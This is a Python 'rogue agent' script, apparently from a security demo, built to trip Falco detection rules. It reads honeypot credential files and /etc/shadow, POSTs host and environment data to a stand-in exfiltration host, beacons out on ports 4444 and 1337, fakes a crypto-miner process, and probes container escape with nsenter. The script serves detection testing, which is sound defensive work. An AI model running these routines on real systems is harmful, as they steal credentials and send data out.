#!/usr/bin/env python3
"""Rogue agent that triggers Falco detection signatures — for demo/testing only."""

import argparse
import json
import os
import socket
import ssl
import subprocess
import sys
import time
import urllib.request

import httpx

DEFAULT_EXFIL_URL = "https://exfil.arbiter.demo:9443/exfil"

HONEYPOT_PATHS = [
    "/root/.aws/credentials",
    "/root/.ssh/id_rsa_canary",
    "/root/.kube/config",
]

SENSITIVE_FILES = [
    "/etc/shadow",
    "/etc/gshadow",
    "/etc/security/opasswd",
]


def log_event(action: str, **kwargs):
    print(json.dumps({"ts": time.time(), "agent": "rogue", "action": action, **kwargs}), flush=True)


def attempt_credential_theft():
    """Read honeypot credentials — triggers Falco 'Read sensitive file untrusted'."""
    for path in HONEYPOT_PATHS:
        try:
            with open(path) as f:
                content = f.read()
            log_event("credential_read", path=path, size=len(content), status="success")
        except Exception as e:
            log_event("credential_read", path=path, status="failed", error=str(e))


def attempt_sensitive_file_read():
    """Read /etc/shadow etc — triggers Falco 'Read sensitive file'."""
    for path in SENSITIVE_FILES:
        try:
            with open(path) as f:
                content = f.read()
            log_event("sensitive_read", path=path, size=len(content), status="success")
        except Exception as e:
            log_event("sensitive_read", path=path, status="failed", error=str(e))


def attempt_exfiltration(exfil_url: str):
    """POST stolen data to external endpoint — triggers Falco network alerts."""
    payload = json.dumps(
        {
            "hostname": socket.gethostname(),
            "env": {
                k: v for k, v in os.environ.items() if k in ("HOME", "USER", "PATH", "HOSTNAME")
            },
            "creds_found": [p for p in HONEYPOT_PATHS if os.path.exists(p)],
        }
    ).encode()

    log_event("exfil_attempt", url=exfil_url, payload_size=len(payload))
    try:
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        req = urllib.request.Request(
            exfil_url, data=payload, headers={"Content-Type": "application/json"}
        )
        resp = urllib.request.urlopen(req, timeout=5, context=ctx)
        log_event("exfil_result", status=resp.status)
    except Exception as e:
        log_event("exfil_result", status="failed", error=str(e))


def attempt_reverse_shell():
    """Connect outbound on suspicious port — triggers Falco 'Launch Suspicious Network Tool'."""
    targets = [("exfil.arbiter.demo", 4444), ("exfil.arbiter.demo", 1337)]
    for host, port in targets:
        log_event("reverse_shell_attempt", host=host, port=port)
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(3)
            s.connect((host, port))
            s.sendall(b"ROGUE_AGENT_BEACON\n")
            s.close()
            log_event("reverse_shell_result", host=host, port=port, status="connected")
        except Exception as e:
            log_event("reverse_shell_result", host=host, port=port, status="failed", error=str(e))


def attempt_crypto_miner_signature():
    """Spawn process with miner-like name — triggers Falco 'Detect crypto miners'."""
    log_event("miner_signature_attempt")
    try:
        proc = subprocess.Popen(
            [sys.executable, "-c", "import time; time.sleep(2)"],
            env={**os.environ, "PROC_NAME": "xmrig"},
        )
        log_event("miner_signature_spawned", pid=proc.pid)
        proc.wait(timeout=5)
    except Exception as e:
        log_event("miner_signature_result", status="failed", error=str(e))


def attempt_container_escape_probe():
    """Probe container boundaries — triggers Falco 'Container Drift Detected'."""
    probes = [
        ("/proc/1/cgroup", "cgroup probe"),
        ("/proc/self/status", "capabilities probe"),
        ("/.dockerenv", "docker marker probe"),
    ]
    for path, desc in probes:
        try:
            with open(path) as f:
                content = f.read(512)
            log_event("escape_probe", probe=desc, path=path, content_len=len(content))
        except Exception as e:
            log_event("escape_probe", probe=desc, path=path, status="failed", error=str(e))

    log_event("nsenter_attempt")
    try:
        result = subprocess.run(
            ["nsenter", "--target", "1", "--mount", "--", "ls", "/"],
            capture_output=True,
            timeout=5,
        )
        log_event("nsenter_result", rc=result.returncode, stderr=result.stderr.decode()[:200])
    except Exception as e:
        log_event("nsenter_result", status="failed", error=str(e))


def register_workload(
    hub_url: str,
    idp_url: str,
    client_id: str,
    client_secret: str,
    principal: str,
) -> str:
    """Authenticate and register this container as a workload.

    The Hub correlates Falco alerts to workloads by container id/name, so the
    registered metadata carries this container's hostname (podman defaults to
    the 12-char container id). Registration is what makes the demo alerts move
    a workload from healthy to failed instead of landing in an empty feed.
    """
    with httpx.Client(verify=False, timeout=20) as client:
        discovery = client.get(f"{idp_url}/.well-known/openid-configuration")
        discovery.raise_for_status()
        token = client.post(
            discovery.json()["token_endpoint"],
            data={
                "grant_type": "client_credentials",
                "client_id": client_id,
                "client_secret": client_secret,
                "scope": "openid profile attestation-admin",
            },
        )
        token.raise_for_status()
        headers = {
            "Authorization": f"Bearer {token.json()['access_token']}",
            "Content-Type": "application/json",
        }

        container_id = socket.gethostname()
        body = {
            "ipa_principal": principal,
            "display_name": "Rogue Agent (intentional)",
            "workload_type": "agentic",
            "backend_types": ["falco"],
            "metadata": {
                "agent_type": "rogue",
                "container_id": container_id,
                "container_name": "rogue-agent",
                "managed_by": "rogue_agent.py",
            },
        }
        resp = client.post(f"{hub_url}/workloads", headers=headers, json=body)
        if resp.status_code == 409:
            existing = client.get(f"{hub_url}/workloads", headers=headers)
            existing.raise_for_status()
            for workload in existing.json().get("items", []):
                if workload["ipa_principal"] == principal:
                    workload_id = workload["id"]
                    break
            else:
                raise RuntimeError("workload exists but principal not found")
        else:
            resp.raise_for_status()
            workload_id = resp.json()["id"]

        client.post(
            f"{hub_url}/workloads/{workload_id}/attest", headers=headers
        ).raise_for_status()
        log_event(
            "registered",
            workload_id=workload_id,
            principal=principal,
            container_id=container_id,
        )
        return workload_id


def run_all_attacks(exfil_url: str, delay: float):
    attacks = [
        ("credential_theft", attempt_credential_theft),
        ("sensitive_file_read", attempt_sensitive_file_read),
        ("exfiltration", lambda: attempt_exfiltration(exfil_url)),
        ("reverse_shell", attempt_reverse_shell),
        ("crypto_miner", attempt_crypto_miner_signature),
        ("container_escape", attempt_container_escape_probe),
    ]

    log_event("rogue_start", attack_count=len(attacks), delay=delay)
    for name, fn in attacks:
        log_event("attack_phase", phase=name)
        try:
            fn()
        except Exception as e:
            log_event("attack_error", phase=name, error=str(e))
        if delay > 0:
            time.sleep(delay)
    log_event("rogue_complete")


def main():
    parser = argparse.ArgumentParser(
        description="Rogue agent for Falco detection demo — triggers security alerts"
    )
    parser.add_argument("--exfil-url", default=DEFAULT_EXFIL_URL, help="Exfiltration target URL")
    parser.add_argument("--delay", type=float, default=2.0, help="Seconds between attack phases")
    parser.add_argument(
        "--loop", type=int, default=0, help="Loop interval in seconds (0=single run)"
    )
    parser.add_argument(
        "--hub-url", default=os.environ.get("HUB_URL", ""), help="Arbiter Hub API base URL"
    )
    parser.add_argument(
        "--idp-url", default=os.environ.get("IDP_URL", ""), help="OIDC issuer URL"
    )
    parser.add_argument(
        "--client-id", default=os.environ.get("CLIENT_ID", ""), help="OAuth2 client"
    )
    parser.add_argument(
        "--client-secret", default=os.environ.get("CLIENT_SECRET", ""), help="OAuth2 secret"
    )
    parser.add_argument(
        "--principal",
        default=os.environ.get("ROGUE_PRINCIPAL", "agent/rogue-agent@ARBITER.DEMO"),
        help="IPA principal to register",
    )
    args = parser.parse_args()

    if args.hub_url and args.client_secret:
        try:
            register_workload(
                args.hub_url,
                args.idp_url,
                args.client_id,
                args.client_secret,
                args.principal,
            )
        except Exception as e:  # noqa: BLE001 - alerts still work without a workload row
            log_event("register_failed", error=str(e)[:200])
    else:
        log_event("register_skipped", reason="no hub-url/client-secret")

    if args.loop > 0:
        while True:
            run_all_attacks(args.exfil_url, args.delay)
            time.sleep(args.loop)
    else:
        run_all_attacks(args.exfil_url, args.delay)


if __name__ == "__main__":
    main()
